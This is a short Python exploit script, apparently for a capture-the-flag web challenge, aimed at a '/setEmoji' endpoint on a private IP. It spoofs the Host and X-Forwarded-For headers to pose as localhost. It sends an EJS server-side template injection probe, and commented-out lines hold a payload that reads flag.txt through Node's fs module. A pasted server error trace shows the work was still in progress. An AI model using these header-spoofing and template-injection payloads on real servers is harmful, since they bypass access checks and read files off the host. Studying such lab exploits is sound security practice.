#!/usr/bin/env nix-shell
#! nix-shell -i python3 -p python313Packages.requests python3

import requests

TARGET = "http://10.1.192.177/setEmoji"

header = {
    # "content-type": "application/x-www-form-urlencoded",
    "host": "localhost",
    "x-forwarded-for": "127.0.0.1",
}

# postdata = "%F0%9F%98%8A%F0%9F%98%84%F0%9F%98%83%F0%9F%98%81%F0%9F%98%86%F0%9F%98%85%F0%9F%98%82%F0%9F%A4%A3%F0%9F%98%87%F0%9F%99%82%F0%9F%99%83%F0%9F%98%89%F0%9F%98%8C%F0%9F%98%8D%F0%9F%A5%B0%F0%9F%98%98%F0%9F%98%97%F0%9F%98%99%F0%9F%98%9A%F0%9F%98%8B%F0%9F%98%9B%F0%9F%98%9D%F0%9F%98%9C%F0%9F%A4%AA%F0%9F%A4%A8%F0%9F%A7%90%F0%9F%A4%93%F0%9F%98%8E%F0%9F%A4%A9%F0%9F%A5%B3%F0%9F%98%8F%F0%9F%98%92%F0%9F%98%9E%F0%9F%98%94%F0%9F%98%9F%F0%9F%98%95%F0%9F%99%81%E2%98%B9%EF%B8%8F%F0%9F%98%A3%F0%9F%98%96%F0%9F%98%AB%F0%9F%98%A9%F0%9F%A5%BA%F0%9F%98%A2%F0%9F%98%AD%F0%9F%98%A4%F0%9F%98%A0%F0%9F%98%A1%F0%9F%A4%AC%F0%9F%A4%AF%F0%9F%98%B3%F0%9F%A5%B5%F0%9F%A5%B6%F0%9F%98%B1%F0%9F%98%A8%F0%9F%98%B0%F0%9F%98%A5%F0%9F%98%93%F0%9F%A4%97%F0%9F%A4%94%F0%9F%A4%AD%F0%9F%A4%AB%F0%9F%A4%A5%F0%9F%98%B6%F0%9F%98%90%F0%9F%98%91%F0%9F%98%AC%F0%9F%99%84%F0%9F%98%AF%F0%9F%98%A6%F0%9F%98%A7%F0%9F%98%AE%F0%9F%98%B2%F0%9F%A5%B1%F0%9F%98%B4%F0%9F%A4%A4%F0%9F%98%AA%F0%9F%98%B5%F0%9F%A4%90%F0%9F%A5%B4%F0%9F%A4%A2%F0%9F%A4%AE%F0%9F%A4%A7%F0%9F%98%B7%F0%9F%A4%92%F0%9F%A4%95%F0%9F%A4%91%F0%9F%A4%A0%F0%9F%98%88%F0%9F%91%BF%F0%9F%91%B9%F0%9F%91%BA%F0%9F%A4%A1%F0%9F%92%A9%F0%9F%91%BB%F0%9F%92%80%E2%98%A0%EF%B8%8F%F0%9F%91%BD%F0%9F%91%BE%F0%9F%A4%96%F0%9F%8E%83%F0%9F%98%BA%F0%9F%98%B8%F0%9F%98%B9%F0%9F%98%BB%F0%9F%98%BC%F0%9F%98%BD%F0%9F%99%80%F0%9F%98%BF%F0%9F%98%BE%F0%9F%99%88%F0%9F%99%89%F0%9F%99%8A%F0%9F%92%8B%F0%9F%91%8B%F0%9F%A4%9A%F0%9F%96%90%EF%B8%8F%E2%9C%8B%F0%9F%96%96%F0%9F%91%8C%F0%9F%A4%8F%E2%9C%8C%EF%B8%8F%F0%9F%A4%9E%F0%9F%A4%9F%F0%9F%A4%98%F0%9F%A4%99%F0%9F%91%88%F0%9F%91%89%F0%9F%91%86%F0%9F%96%95%F0%9F%91%87%E2%98%9D%EF%B8%8F%F0%9F%91%8D%F0%9F%91%8E%F0%9F%91%8A%E2%9C%8A%F0%9F%A4%9B%F0%9F%A4%9C%F0%9F%91%8F%F0%9F%99%8C%F0%9F%91%90%F0%9F%A4%B2%F0%9F%A4%9D%F0%9F%99%8F"

# postdata = '{"emoji": "<%= global.process.mainModule.require(\"fs\").readFileSync(\"./flag.txt\", \"utf8\") %>"}'
# postdata = {"emoji": "<%= global.process.mainModule.require('fs').readFileSync('./flag.txt', 'utf8') %>"}
postdata = '{"emoji": "<%= 7*7 %>"}'
# payload = f"emoji={postdata}"

res = requests.post(TARGET, headers=header, json=postdata)

print(res.headers)
print(res.content)


getres = requests.get("http://10.1.192.177")
print(getres.text)

# <pre>SyntaxError: Expected &#39;,&#39; or &#39;}&#39; after property value in JSON at position
# 23 (line 1 column 24)<br> &nbsp; &nbsp;at JSON.parse (&lt;anonymous&gt;)<br> &nbsp;
# &nbsp;at parse (/emoji_profile/node_modules/body-parser/lib/types/json.js:92:19)<br> &nbsp; &nbsp;
# at /emoji_profile/node_modules/body-parser/lib/read.js:128:18<br> &nbsp; &nbsp;at AsyncResource.runInAsyncScope
# (node:async_hooks:214:14)<br> &nbsp; &nbsp;at invokeCallback (/emoji_profile/node_modules/raw-body/index.js:238:16)<br>
# &nbsp; &nbsp;at done (/emoji_profile/node_modules/raw-body/index.js:227:7)<br> &nbsp; &nbsp;at IncomingMessage.onEnd
# (/emoji_profile/node_modules/raw-body/index.js:287:7)<br> &nbsp; &nbsp;at IncomingMessage.emit (node:events:519:28)<br>
# &nbsp; &nbsp;at endReadableNT (node:internal/streams/readable:1698:12)<br> &nbsp; &nbsp;at process.processTicksAndRejections
# (node:internal/process/task_queues:90:21)</pre>
